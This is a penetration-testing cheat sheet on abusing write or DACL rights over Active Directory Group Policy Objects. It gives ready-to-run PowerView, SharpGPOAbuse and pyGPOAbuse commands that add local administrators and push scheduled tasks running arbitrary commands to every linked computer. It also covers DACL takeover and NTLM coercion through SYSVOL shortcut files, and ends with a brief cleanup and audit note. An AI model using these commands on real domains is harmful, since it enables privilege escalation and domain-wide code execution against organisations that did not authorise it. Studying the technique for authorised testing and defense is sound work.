# GPO Abuse

Group Policy Objects (GPOs) apply configuration and security settings to linked Sites, Domains, and Organizational Units (OUs). When a principal holds write or DACL permissions over a GPO (or its `SYSVOL` directory), it can modify policies applied to all linked computers and users.

---

## Prerequisites
- `GenericAll`, `WriteDacl`, or `GenericWrite` on a GPO object (or write access on its `gPCFileSysPath` inside `\\<DOMAIN>\SYSVOL\`).
- Confirm which OUs/computers the GPO is linked to before testing.

---

## 1. Identify Linked Computers & OUs

```powershell
# PowerView: List GPOs and check linked OUs
Get-DomainGPO | Select-Object displayname, name, gpcfilesyspath
Get-DomainOU -GPLink '<GPO_GUID>' | Select-Object name, distinguishedname
```

---

## 2. Policy Modification (Immediate Scheduled Task / Local Admin)

{% tabs %}
{% tab title="Windows (SharpGPOAbuse)" %}
```cmd
# Add user to local Administrators on linked computers
SharpGPOAbuse.exe --AddLocalAdmin --UserAccount <USER> --GPOName "<GPO_NAME>"

# Create an Immediate Scheduled Task
SharpGPOAbuse.exe --AddComputerTask --TaskName "UpdateTask" --Author "<DOMAIN_SHORT>\Administrator" \
  --Command "cmd.exe" --Arguments "/c <COMMAND>" --GPOName "<GPO_NAME>"
```
{% endtab %}
{% tab title="Linux (pyGPOAbuse)" %}
```bash
pygpoabuse.py '<DOMAIN>/<USER>:<PASSWORD>' -gpo-id '<GPO_GUID>' -dc-ip <DC_IP> -f
```
{% endtab %}
{% endtabs %}

---

## 3. GPO DACL Modification & Coercion

If you hold `WriteDacl` on a GPO, grant yourself full control first (or use `write_gpo_dacl` inside an `ntlmrelayx` shell). When only `SYSVOL` file write is available, placing a `.lnk` or modifying scripts pointing to a UNC path can redirect NTLM authentication.

{% hint style="warning" %}
**Cleanup & Defense:** Always remove test tasks, GPO edits, and temporary ACLs after lab verification. Restrict GPO edit rights to Tier-0 admins and audit **Event ID `5136`** (Directory Service Object Modified).
{% endhint %}

